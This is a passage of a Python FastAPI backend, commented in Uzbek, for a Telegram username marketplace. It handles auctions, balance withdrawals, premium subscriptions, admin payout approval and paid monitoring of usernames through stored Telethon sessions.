                    FROM listings l LEFT JOIN users u ON l.seller_id = u.telegram_id
                    WHERE l.status='active'
                    ORDER BY l.price DESC LIMIT 10
                """) as c2:
                    rows = [dict(r) for r in await c2.fetchall()]
    return rows

# ── AUCTION BID ENDPOINT ──────────────────────
@app.post("/api/auction/bid")
async def api_auction_bid(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    tid = user['id']
    listing_id = int(data.get('listing_id', 0))
    bid_amount = int(data.get('bid_amount', 0))
    
    row = await get_user(tid)
    if not row or not row.get('session_string'):
        return {"ok": False, "error": "Avval akkauntingizni ulang!"}
        
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT * FROM listings WHERE id=? AND status='active' AND is_auction=1", (listing_id,)) as c:
            listing = await c.fetchone()
        if not listing:
            return {"ok": False, "error": "Auksion topilmadi yoki yakunlangan"}
        if listing['seller_id'] == tid:
            return {"ok": False, "error": "O'z auksioningizga stavka bera olmaysiz"}
            
        # Auksion muddati tugaganmi tekshirish
        if listing['auction_ends_at'] and time.time() > listing['auction_ends_at']:
            return {"ok": False, "error": "Auksion vaqti tugagan"}
            
        min_bid = max(listing['price'], (listing['current_bid'] or listing['price']) + 1000)
        if bid_amount < min_bid:
            return {"ok": False, "error": f"Minimal stavka: {min_bid:,} so'm"}
        if (row.get('balance') or 0) < bid_amount:
            return {"ok": False, "error": f"Balansingiz yetarli emas ({bid_amount:,} so'm kerak)"}
            
        prev_bidder = listing['highest_bidder_id']
        await db.execute("UPDATE listings SET current_bid=?, highest_bidder_id=? WHERE id=?", (bid_amount, tid, listing_id))
        await db.commit()
        
        if prev_bidder and prev_bidder != tid:
            try:
                await bot.send_message(
                    prev_bidder,
                    f"⚡ <b>Stavka oshirildi!</b>\n\n"
                    f"@{listing['username']} auksionida sizning stavkangizdan yuqori "
                    f"(<b>{bid_amount:,} so'm</b>) stavka berildi.\n"
                    f"Qaytadan stavka bering!",
                    parse_mode="HTML"
                )
            except Exception: pass
        
    return {"ok": True, "message": f"Stavka qabul qilindi: {bid_amount:,} so'm"}


# ── AUCTION AUTO-CLOSE BACKGROUND LOOP ────────
async def auction_close_loop(bot_instance):
    """Har 2 daqiqada muddati o'tgan auksionlarni yopadi"""
    while True:
        try:
            await asyncio.sleep(120)  # 2 daqiqa
            now = time.time()
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                db.row_factory = aiosqlite.Row
                # Muddati o'tgan va hali active bo'lgan auksionlarni olish
                async with db.execute("""
                    SELECT * FROM listings
                    WHERE is_auction=1 AND status='active'
                      AND auction_ends_at > 0 AND auction_ends_at <= ?
                """, (now,)) as c:
                    expired = await c.fetchall()
            
            for listing in expired:
                lid        = listing['id']
                username   = listing['username']
                seller_id  = listing['seller_id']
                winner_id  = listing['highest_bidder_id']
                final_bid  = listing['current_bid'] or 0
                
                if winner_id and final_bid > 0:
                    # G'olib bor — sotuvni yakunlaymiz
                    winner = await get_user(winner_id)
                    if not winner or (winner.get('balance') or 0) < final_bid:
                        # G'olibda pul yetmaydi — e'lonni bekor qilamiz
                        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                            await db.execute("UPDATE listings SET status='cancelled' WHERE id=?", (lid,))
                            await db.commit()
                        try:
                            await bot_instance.send_message(
                                winner_id,
                                f"❌ <b>Auksion bekor qilindi</b>\n\n"
                                f"@{username} auksionini yutdingiz, lekin balansingiz yetarli emas!",
                                parse_mode="HTML"
                            )
                        except Exception: pass
                        continue
                    
                    # Komissiya hisoblash
                    seller_user = await get_user(seller_id)
                    is_premium  = seller_user.get('is_premium', 0) if seller_user else 0
                    fee_pct     = 0.05 if is_premium else 0.10
                    seller_net  = int(final_bid * (1 - fee_pct))
                    
                    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                        # Atomik ravishda xaridordan pul yechamiz (balans yetarli bo'lsagina)
                        cur = await db.execute(
                            "UPDATE users SET balance=balance-? WHERE telegram_id=? AND balance>=?", 
                            (final_bid, winner_id, final_bid)
                        )
                        if cur.rowcount == 0:
                            # Balans yetmay qoldi (so'nggi soniyada pul sarflangan)
                            await db.execute("UPDATE listings SET status='cancelled' WHERE id=?", (lid,))
                            await db.commit()
                            try:
                                await bot_instance.send_message(
                                    winner_id,
                                    f"❌ <b>Auksion bekor qilindi</b>\n\n"
                                    f"@{username} auksionini yutdingiz, lekin balansingiz yetarli emas!",
                                    parse_mode="HTML"
                                )
                            except Exception: pass
                            continue

                        # E'lonni yopish
                        await db.execute("UPDATE listings SET status='sold' WHERE id=?", (lid,))
                        # Savdo tarixi
                        await db.execute(
                            "INSERT INTO listing_orders (listing_id, buyer_id, expected_amount, status) VALUES (?,?,?,'pending')",
                            (lid, winner_id, final_bid)
                        )
                        await db.commit()
                    
                    # Username transfer
                    asyncio.create_task(transfer_username(bot_instance, seller_id, winner_id, username))
                    asyncio.create_task(update_channel_listing_post(lid, 'sold'))
                    
                    # G'olibga xabar
                    try:
                        await bot_instance.send_message(
                            winner_id,
                            f"🏆 <b>Auksionni yutdingiz!</b>\n\n"
                            f"@{username} username siz egasiz!\n"
                            f"To'langan: <b>{final_bid:,} so'm</b>\n\n"
                            f"Username akkauntingizga o'tkazilmoqda...",
                            parse_mode="HTML"
                        )
                    except Exception: pass
                    logger.info(f"🏆 Auksion yakunlandi: @{username} → {winner_id} ({final_bid:,} so'm)")
                    
                else:
                    # Hech kim stavka bermagan — e'lonni bekor qilamiz
                    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                        await db.execute("UPDATE listings SET status='cancelled' WHERE id=?", (lid,))
                        await db.commit()
                    asyncio.create_task(update_channel_listing_post(lid, 'cancelled'))
                    try:
                        await bot_instance.send_message(
                            seller_id,
                            f"💭 <b>Auksion yakunlandi</b>\n\n"
                            f"@{username} auksioniga hech kim stavka bermadi.\n"
                            f"E'lon bekor qilindi. Qayta joylashingiz mumkin.",
                            parse_mode="HTML"
                        )
                    except Exception: pass
                    logger.info(f"💭 Auksion bekor: @{username} (stavka yo'q)")
                    
        except asyncio.CancelledError:
            break
        except Exception as e:
            logger.error(f"auction_close_loop xato: {e}")

            
@app.post("/api/check_username")
async def api_check_username(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    username = data.get('username', '').strip().replace('@', '')
    if not username:
        return {"ok": False, "error": "Username kiriting"}
        
    tid = user['id']
    row = await get_user(tid)
    session_str = row.get('session_string') if row else None
    
    # Foydalanuvchida session bo'lmasa, stealth clientlardan birini ishlatamiz
    if not session_str:
        if STEALTH_SESSIONS:
            session_str = STEALTH_SESSIONS[0]
        else:
            return {"ok": False, "error": "Avval Akkaunt bo'limida Telegram akkauntingizni ulang!"}
        
    client = None
    try:
        from telethon import TelegramClient
        from telethon.sessions import StringSession
        from telethon.tl.functions.account import CheckUsernameRequest
        
        client = TelegramClient(StringSession(session_str), API_ID, API_HASH)
        await asyncio.wait_for(client.connect(), timeout=8)
        try:
            res = await client(CheckUsernameRequest(username=username))
            available = bool(res)
        except Exception:
            available = False
        return {"ok": True, "username": username, "available": available}
    except Exception as e:
        return {"ok": False, "error": str(e)}
    finally:
        if client:
            try:
                await client.disconnect()
            except Exception:
                pass
@app.get("/api/seller/balance")
async def api_seller_balance(init_data: str = ""):
    user = verify_init_data(init_data)
    if not user: raise HTTPException(403)
    row = await get_user(user['id'])
    return {"seller_balance": row.get('seller_balance', 0) if row else 0}

@app.get("/api/my/sales")
async def api_my_sales(init_data: str = ""):
    """Foydalanuvchining sotilgan username'lari tarixi"""
    user = verify_init_data(init_data)
    if not user: raise HTTPException(403)
    tid = user['id']
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        # listing_orders + listings + buyers table
        async with db.execute("""
            SELECT 
                l.username,
                l.price,
                lo.created_at,
                lo.buyer_id,
                u.first_name AS buyer_name,
                u.username AS buyer_username
            FROM listing_orders lo
            JOIN listings l ON lo.listing_id = l.id
            LEFT JOIN users u ON lo.buyer_id = u.telegram_id
            WHERE l.seller_id = ?
              AND lo.status = 'completed'
            ORDER BY lo.created_at DESC
            LIMIT 50
        """, (tid,)) as c:
            rows = await c.fetchall()
    
    seller_user = await get_user(tid)
    is_premium = seller_user.get('is_premium', 0) if seller_user else 0
    fee_pct = 0.05 if is_premium else 0.10

    sales = []
    for r in rows:
        price = int(r['price'])
        net = int(price * (1 - fee_pct))
        commission = price - net
        buyer_name = r['buyer_name'] or ''
        buyer_uname = r['buyer_username'] or ''
        buyer_label = f"@{buyer_uname}" if buyer_uname else (buyer_name or f"ID:{r['buyer_id']}")
        # Format date
        try:
            import datetime
            ts = float(r['created_at'])
            dt = datetime.datetime.fromtimestamp(ts)
            date_str = dt.strftime("%d.%m.%Y %H:%M")
        except Exception:
            date_str = "—"
        sales.append({
            "username": r['username'],
            "price": price,
            "net": net,
            "commission": commission,
            "fee_pct": int(fee_pct * 100),
            "buyer": buyer_label,
            "date": date_str,
        })
    return {"ok": True, "sales": sales}

@app.get("/api/my/stats")
async def api_my_stats(init_data: str = ""):
    """Foydalanuvchining to'liq statistikasi sahifasi ma'lumotlari"""
    user = verify_init_data(init_data)
    if not user: raise HTTPException(403)
    tid = user['id']
    
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        
        # 1. User row
        async with db.execute("SELECT * FROM users WHERE telegram_id=?", (tid,)) as c:
            u_row = await c.fetchone()
        u_dict = dict(u_row) if u_row else {}
        
        # 2. Claimed usernames count (registered_usernames / orders)
        async with db.execute(
            "SELECT COUNT(*) FROM registered_usernames ru JOIN orders o ON ru.order_id=o.id WHERE o.telegram_id=?",
            (tid,)
        ) as c:
            total_claimed = (await c.fetchone())[0]
            
        # 3. Active monitoring count
        async with db.execute(
            "SELECT COUNT(*) FROM monitoring_tasks WHERE telegram_id=? AND status='monitoring'",
            (tid,)
        ) as c:
            active_monitoring = (await c.fetchone())[0]
            
        # 4. Total sales and total earned net amount
        async with db.execute("""
            SELECT COUNT(*), COALESCE(SUM(l.price), 0)
            FROM listing_orders lo
            JOIN listings l ON lo.listing_id = l.id
            WHERE l.seller_id = ? AND lo.status = 'completed'
        """, (tid,)) as c:
            s_row = await c.fetchone()
            total_sales_count = s_row[0]
            total_sales_gross = s_row[1]
            
        # Net earnings (taking commission into account)
        is_premium = u_dict.get('is_premium', 0)
        fee_pct = 0.05 if is_premium else 0.10
        total_earned_net = int(total_sales_gross * (1 - fee_pct))
        
        # 5. Listings stats (active & total)
        async with db.execute("SELECT COUNT(*) FROM listings WHERE seller_id=?", (tid,)) as c:
            total_listings = (await c.fetchone())[0]
        async with db.execute("SELECT COUNT(*) FROM listings WHERE seller_id=? AND status='active'", (tid,)) as c:
            active_listings = (await c.fetchone())[0]
            
        # 6. Referral stats
        async with db.execute("SELECT COUNT(*) FROM referrals WHERE referrer_id=?", (tid,)) as c:
            referrals_count = (await c.fetchone())[0]
        referral_earnings = referrals_count * 1000

    return {
        "ok": True,
        "balance": u_dict.get('balance', 0),
        "seller_balance": u_dict.get('seller_balance', 0),
        "is_premium": bool(u_dict.get('is_premium', 0)),
        "premium_until": u_dict.get('premium_until', ''),
        "total_claimed": total_claimed,
        "active_monitoring": active_monitoring,
        "total_sales_count": total_sales_count,
        "total_sales_gross": total_sales_gross,
        "total_earned_net": total_earned_net,
        "total_listings": total_listings,
        "active_listings": active_listings,
        "referrals_count": referrals_count,
        "referral_earnings": referral_earnings
    }


@app.post("/api/seller/withdraw")
async def api_seller_withdraw(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    tid = user['id']
    amount = int(data.get('amount', 0))
    card_number = data.get('card_number','').strip()
    card_owner = data.get('card_owner','').strip()
    
    if not card_number or not card_owner:
        return {"ok": False, "error": "Karta raqami va egasini kiriting"}
    
    row = await get_user(tid)
    seller_bal = row.get('seller_balance', 0) if row else 0
    if amount < 10000:
        return {"ok": False, "error": "Minimal yechib olish: 10,000 so'm"}
    if seller_bal < amount:
        return {"ok": False, "error": f"Sotuvchi balansingiz yetarli emas ({seller_bal:,} so'm)"}
    
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        # ATOMIK: balans yetarli BO'LGANDAGINA yechamiz (bir vaqtda ikki so'rov pulni ikki marta yechmasin)
        cur = await db.execute(
            "UPDATE users SET seller_balance=seller_balance-? WHERE telegram_id=? AND seller_balance>=?",
            (amount, tid, amount)
        )
        if cur.rowcount == 0:
            await db.commit()
            return {"ok": False, "error": f"Sotuvchi balansingiz yetarli emas ({seller_bal:,} so'm)"}
        await db.execute("INSERT INTO withdrawals (telegram_id, amount, card_number, card_owner) VALUES (?,?,?,?)",
                         (tid, amount, card_number, card_owner))
        await db.commit()
    
    # Admin ga xabar
    first_name = user.get('first_name', 'Foydalanuvchi')
    for admin_id in ADMIN_IDS:
        try:
            await bot.send_message(
                admin_id,
                f"💸 <b>Pul yechish so'rovi!</b>\n\n"
                f"👤 {first_name} (ID: {tid})\n"
                f"💰 Summa: <b>{amount:,} so'm</b>\n"
                f"💳 Karta: <b>{card_number}</b>\n"
                f"👤 Egasi: <b>{card_owner}</b>\n\n"
                f"Admin paneldan tasdiqlang yoki rad eting.",
                parse_mode="HTML"
            )
        except: pass
    
    return {"ok": True, "message": "So'rovingiz qabul qilindi. Admin 24 soat ichida to'lov amalga oshiradi va sizga xabar beriladi."}

@app.post("/api/seller/transfer")
async def api_seller_transfer(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    tid = user['id']
    amount = int(data.get('amount', 0))
    
    if amount < 1000:
        return {"ok": False, "error": "Minimal o'tkazma: 1,000 so'm"}
    
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        cur = await db.execute(
            "UPDATE users SET seller_balance=seller_balance-?, balance=balance+? WHERE telegram_id=? AND seller_balance>=?",
            (amount, amount, tid, amount)
        )
        if cur.rowcount == 0:
            return {"ok": False, "error": "Sotuvchi balansingiz yetarli emas"}
        await db.commit()
    
    return {"ok": True, "message": f"{amount:,} so'm asosiy balansga o'tkazildi!"}

# ── PREMIUM & SUBSCRIPTIONS ────────────────────
@app.post("/api/premium/buy")
async def api_premium_buy(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    tid = user['id']
    
    PREMIUM_PRICE = int(await get_setting("premium_price", 20000))
    row = await get_user(tid)
    if not row: return {"ok": False, "error": "Foydalanuvchi topilmadi"}
    
    if not await deduct_balance(tid, PREMIUM_PRICE):
        return {"ok": False, "error": f"Premium uchun {PREMIUM_PRICE:,} so'm kerak. Balansingiz yetarli emas."}
        
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute("UPDATE users SET is_premium=1, premium_until=datetime('now', '+30 days') WHERE telegram_id=?", (tid,))
        await db.commit()
    return {"ok": True}

@app.get("/api/subscriptions")
async def api_subscriptions_get(init_data: str = ""):
    user = verify_init_data(init_data)
    if not user: raise HTTPException(403)
    tid = user['id']
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT id, keyword FROM keyword_subscriptions WHERE user_id=?", (tid,)) as c:
            return [dict(r) for r in await c.fetchall()]

@app.post("/api/subscriptions/add")
async def api_subscriptions_add(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    tid = user['id']
    keyword = data.get('keyword','').strip().lower()
    if len(keyword) < 3: return {"ok": False, "error": "Kamida 3 ta harf kiriting"}
    
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute("INSERT INTO keyword_subscriptions (user_id, keyword) VALUES (?, ?)", (tid, keyword))
        await db.commit()
    return {"ok": True}

@app.post("/api/subscriptions/remove")
async def api_subscriptions_remove(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    tid = user['id']
    sub_id = data.get('id')
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute("DELETE FROM keyword_subscriptions WHERE id=? AND user_id=?", (sub_id, tid))
        await db.commit()
    return {"ok": True}

# ── ADMIN WITHDRAWALS ──────────────────────────
@app.get("/api/admin/withdrawals")
async def admin_withdrawals(x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("""
            SELECT w.*, u.first_name FROM withdrawals w 
            LEFT JOIN users u ON w.telegram_id=u.telegram_id
            ORDER BY w.id DESC LIMIT 100
        """) as c:
            return [dict(r) for r in await c.fetchall()]

@app.post("/api/admin/withdrawal/confirm")
async def admin_withdrawal_confirm(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    data = await request.json()
    wid = data['withdrawal_id']
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT * FROM withdrawals WHERE id=?", (wid,)) as c:
            w = await c.fetchone()
        if not w: return {"ok": False, "error": "Topilmadi"}
        await db.execute("UPDATE withdrawals SET status='paid' WHERE id=?", (wid,))
        await db.commit()
    try:
        await bot.send_message(
            w['telegram_id'],
            f"✅ <b>To'lov amalga oshirildi!</b>\n\n"
            f"💰 <b>{w['amount']:,} so'm</b> kartangizga o'tkazildi.\n"
            f"💳 Karta: <b>{w['card_number']}</b>",
            parse_mode="HTML"
        )
    except: pass
    return {"ok": True}

@app.post("/api/admin/withdrawal/reject")
async def admin_withdrawal_reject(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    data = await request.json()
    wid = data['withdrawal_id']
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT * FROM withdrawals WHERE id=?", (wid,)) as c:
            w = await c.fetchone()
        if not w: return {"ok": False, "error": "Topilmadi"}
        await db.execute("UPDATE withdrawals SET status='rejected' WHERE id=?", (wid,))
        # Pulni qaytarish
        await db.execute("UPDATE users SET seller_balance=seller_balance+? WHERE telegram_id=?", (w['amount'], w['telegram_id']))
        await db.commit()
    try:
        await bot.send_message(
            w['telegram_id'],
            f"❌ <b>To'lov rad etildi.</b>\n\n"
            f"<b>{w['amount']:,} so'm</b> sotuvchi balansingizga qaytarildi.",
            parse_mode="HTML"
        )
    except: pass
    return {"ok": True}

@app.get("/api/card")
async def api_card():
    card = await get_active_card()
    if card:
        return {"card": card.get("card_number", ""), "card_owner": card.get("card_owner", ""), "card_id": card.get("id")}
    return {"card": "", "card_owner": "", "card_id": None}

@app.post("/api/topup/request")
async def api_topup_request(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user:
        raise HTTPException(403)
    tid = user['id']
    amount = int(data.get('amount', 0))
    if amount < 15000:
        return {"ok": False, "error": "Eng kamida 15,000 so'm"}
    
    # Generate unique amount (add 1 to 99 tiyin)
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        # Eski to'lovlarni avtomatik muddati o'tgan deb belgilaymiz (600 soniya = 10 daqiqa)
        await db.execute("UPDATE topups SET status='expired' WHERE status='pending' AND created_at <= (strftime('%s','now') - 600)")
        await db.commit()
        
        for _ in range(100):
            unique_amount = amount + random.randint(1, 99)
            async with db.execute("SELECT id FROM topups WHERE expected_amount=? AND status='pending'", (unique_amount,)) as c:
                if not await c.fetchone():
                    # Unikal summa topildi
                    await db.execute("INSERT INTO topups (telegram_id, expected_amount) VALUES (?, ?)", (tid, unique_amount))
                    await db.commit()
                    return {"ok": True, "amount": unique_amount, "expires_in": 600}
    
    return {"ok": False, "error": "Bandlik yuqori, keyinroq urining"}

@app.get("/api/orders")
async def api_orders(init_data: str = ""):
    user = verify_init_data(init_data)
    if not user:
        raise HTTPException(403)
    tid = user['id']
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT * FROM orders WHERE telegram_id=? ORDER BY id DESC LIMIT 20", (tid,)) as c:
            orders = [dict(o) for o in await c.fetchall()]
        for o in orders:
            async with db.execute("SELECT username FROM registered_usernames WHERE order_id=?", (o['id'],)) as c:
                o['usernames'] = [r[0] for r in await c.fetchall()]
    return orders

@app.post("/api/monitor/start")
async def api_monitor_start(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    tid = user['id']
    usernames_str = data.get('username','').strip()
    
    if not usernames_str:
        return {"ok": False, "error": "Username kiritilmadi"}
        
    row = await get_user(tid)
    if not row or not row.get('session_string'):
        return {"ok": False, "error": "Akkaunt ulanmagan"}
        
    # Split string by commas, newlines, or spaces
    import re
    raw_list = re.split(r'[,\n\s]+', usernames_str)
    valid_usernames = set()
    invalid_usernames = set()

    # Telegram username validatsiyasi: 5-32 belgi, faqat a-z, 0-9, _
    uname_pattern = re.compile(r'^[a-z0-9_]{5,32}$')

    for u in raw_list:
        u = u.replace('@', '').strip().lower()
        if not u:
            continue
        if uname_pattern.match(u):
            valid_usernames.add(u)
        else:
            invalid_usernames.add(u)
            
    if not valid_usernames:
        inv_sample = ", ".join(list(invalid_usernames)[:3]) if invalid_usernames else ""
        return {
            "ok": False, 
            "error": f"❌ Kiritilgan ({inv_sample or 'matn'}) yaroqsiz! Usernameda apostrof ('), qo'shtirnoq (\") va maxsus belgilar TAQIQLANGAN. Faqat a-z, 0-9 va _ kiritilishi shart (kamida 5 belgi)."
        }
        
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        # Check existing targets for this user (case-insensitive)
        existing_targets = set()
        for u in valid_usernames:
            async with db.execute(
                "SELECT id FROM monitoring_tasks WHERE telegram_id=? AND LOWER(username)=LOWER(?) AND status='monitoring'", 
                (tid, u)
            ) as c:
                if await c.fetchone():
                    existing_targets.add(u)
                    
        new_targets = valid_usernames - existing_targets
        
        if not new_targets:
            return {"ok": False, "error": "Kiritilgan barcha username'lar allaqachon nishonga qo'shilgan!"}

        # Fragment checking
        import aiohttp
        fragment_targets = set()
        async with aiohttp.ClientSession() as session:
            for u in list(new_targets):
                is_frag = await check_if_fragment_username(session, u)
                if is_frag:
                    fragment_targets.add(u)
        
        new_targets = new_targets - fragment_targets
        
        if fragment_targets:
            frag_sample = ", ".join([f"@{x}" for x in list(fragment_targets)[:3]])
            if not new_targets:
                return {
                    "ok": False,
                    "error": f"❌ {frag_sample} Fragment.com auksionida/NFT formatida! Telegram qoidalariga ko'ra Fragmentdagi nomlarni oddiy usulda band qilib bo'lmaydi va nishonga olib bo'lmaydi."
                }

        price_per_item = int(await get_setting("monitor_price", 10000)) # Kafolat puli (monitor qilish uchun)
        total_price = price_per_item * len(new_targets)
        
        user_balance = int(row.get('balance') or 0)
        if user_balance < total_price:
            return {
                "ok": False, 
                "error": f"Balans yetarli emas (Kerak: {total_price:,} so'm, Mavjud: {user_balance:,} so'm)"
            }
            
        # ATOMIK: balans yetarli BO'LGANDAGINA yechamiz (bir vaqtda ikki so'rov pulni ikki marta yechmasin)
        dcur = await db.execute(
            "UPDATE users SET balance = balance - ? WHERE telegram_id = ? AND balance >= ?",
            (total_price, tid, total_price)
        )
        if dcur.rowcount == 0:
            await db.commit()
            return {
                "ok": False,
                "error": f"Balans yetarli emas (Kerak: {total_price:,} so'm, Mavjud: {user_balance:,} so'm)"
            }

        # Insert all new targets (paid_amount saqlaymiz — keyin refund uchun)
        for u in new_targets:
            await db.execute(
                "INSERT INTO monitoring_tasks (telegram_id, username, paid_amount) VALUES (?,?,?)",
                (tid, u, price_per_item)
            )
        await db.commit()

    # Yangi qo'shilgan usernamelarni darhol tekshirish navbatiga yuboramiz
    session_str = row.get('session_string', '') or ''
    if instant_check_queue is not None and session_str:
        for u in new_targets:
            await instant_check_queue.put((tid, u, session_str))
            logger.info(f"⚡ [QUEUED] @{u} darhol tekshirish navbatiga qo'shildi (user: {tid})")

    added_count = len(new_targets)
    msg = f"✅ {added_count} ta username nishonga olindi (-{total_price:,} so'm)!"
    if existing_targets:
        msg += f" (Qolgan {len(existing_targets)} tasi allaqachon qo'shilgan)"
    if fragment_targets:
        msg += f" (Qolgan {len(fragment_targets)} tasi Fragmentda bo'lgani uchun qo'shilmadi)"

    return {"ok": True, "message": msg}

@app.get("/api/monitor/list")
async def api_monitor_list(init_data: str = "", offset: int = 0, limit: int = 100):
    user = verify_init_data(init_data)
    if not user: raise HTTPException(403)
    
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        
        # Get total count
        async with db.execute("SELECT COUNT(*) as count FROM monitoring_tasks WHERE telegram_id=?", (user['id'],)) as c:
            row = await c.fetchone()
            total_count = row['count'] if row else 0
            
        # Get paginated tasks
        async with db.execute("SELECT * FROM monitoring_tasks WHERE telegram_id=? ORDER BY id DESC LIMIT ? OFFSET ?", (user['id'], limit, offset)) as c:
            tasks = [dict(r) for r in await c.fetchall()]
            
    return {"ok": True, "tasks": tasks, "total_count": total_count}

@app.post("/api/monitor/delete")
async def api_monitor_delete(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    tid = user['id']
    task_id = data.get('task_id')
    if not task_id:
        return {"ok": False, "error": "Task ID kiritilmadi"}
    
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        # Nishonni topamiz
        async with db.execute(
            "SELECT paid_amount FROM monitoring_tasks WHERE id=? AND telegram_id=?",
            (task_id, tid)
        ) as c:
            task_row = await c.fetchone()
        
        if not task_row:
            return {"ok": False, "error": "Nishon topilmadi"}
        
        paid = int(task_row['paid_amount'] or 0)
        refund = paid // 2  # 50% qaytarish
        
        # Nishonni o'chirish
        await db.execute(
            "DELETE FROM monitoring_tasks WHERE id=? AND telegram_id=?",
            (task_id, tid)
        )
        # 50% refund
        if refund > 0:
            await db.execute(
                "UPDATE users SET balance = balance + ? WHERE telegram_id = ?",
                (refund, tid)
            )
        await db.commit()
    
    msg = f"Nishon o'chirildi."
    if refund > 0:
        msg = f"Nishon o'chirildi. Balansingizga {refund:,} so'm (50%) qaytarildi."
    return {"ok": True, "refund": refund, "message": msg}

@app.get("/api/admin/listings")
async def admin_listings_get(x_admin_token: str = Header(default=""), search: str = "", status: str = ""):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    
    query = "SELECT * FROM listings WHERE status != 'cancelled'"
    params = []
    if status:
        query = "SELECT * FROM listings WHERE status=?"
        params.append(status)
    if search:
        query += " AND (username LIKE ? OR seller_id LIKE ?)"
        params.append(f"%{search}%")
        params.append(f"%{search}%")
    query += " ORDER BY id DESC LIMIT 200"
    
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute(query, params) as c:
            listings = [dict(r) for r in await c.fetchall()]
    return {"ok": True, "listings": listings}

@app.delete("/api/admin/listings/{listing_id}")
async def admin_listing_delete(listing_id: int, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    
    # Kanaldagi postni o'chirish
    try:
        await update_channel_listing_post(listing_id, 'cancelled')
    except Exception as e:
        logger.warning(f"Admin delete listing channel post error: {e}")

    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute("DELETE FROM listings WHERE id=?", (listing_id,))
        await db.commit()
    return {"ok": True}

@app.post("/api/search/start")
async def api_search_start(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user:
        raise HTTPException(403)
    tid = user['id']
    cat = data.get('category','').strip()
    lang = data.get('lang', 'uz')
    qty = int(data.get('quantity', 1))
    qty = max(1, min(10, qty))  # 1-10 oralig'ida cheklash

    if not cat:
        return {"ok": False, "error": "Kategoriya kiritilmadi"}

    # Kategoriyaga qarab narx (server tomonda, aldab bo'lmaydi)
    CATEGORY_PRICES = {
        'qisqa': 15000,   # Qisqa noyob so'z
        'turli': 10000,   # Turli ko'rinishdagi
        'custom': 5000,   # O'zim kiritaman
        'ism': 25000,
        'familiya': 25000,
        'brend': 25000,
        'lavozim': 25000,
        'kasb': 25000,
    }
    # custom: o'zim kiritaman
    cat_key = cat.split(':')[0] if ':' in cat else cat
    unit_price = CATEGORY_PRICES.get(cat_key, 5000)  # default = custom narxi

    row = await get_user(tid)
    if not row or not row['session_string']:
        return {"ok": False, "error": "Akkaunt ulanmagan"}

    # Narxni kategoriyaga qarab hisoblash (100% haqiqiy narx yechiladi)
    total_price = qty * unit_price
    if not await deduct_balance(tid, total_price):
        return {"ok": False, "error": f"Balans yetarli emas ({total_price:,} so'm kerak)"}

    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        cur = await db.execute(
            "INSERT INTO search_tasks (telegram_id, category, paid_qty, lang, charged_amount, used_free) VALUES (?, ?, ?, ?, ?, ?)",
            (tid, cat, qty, lang, total_price, 0)
        )
        search_id = cur.lastrowid
        await db.commit()

    async def _run_search_safe():
        try:
            await asyncio.wait_for(search_sniper(tid, search_id, cat, lang=lang), timeout=130)
        except asyncio.TimeoutError:
            logger.error(f"search_sniper timeout for search_id={search_id}")
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
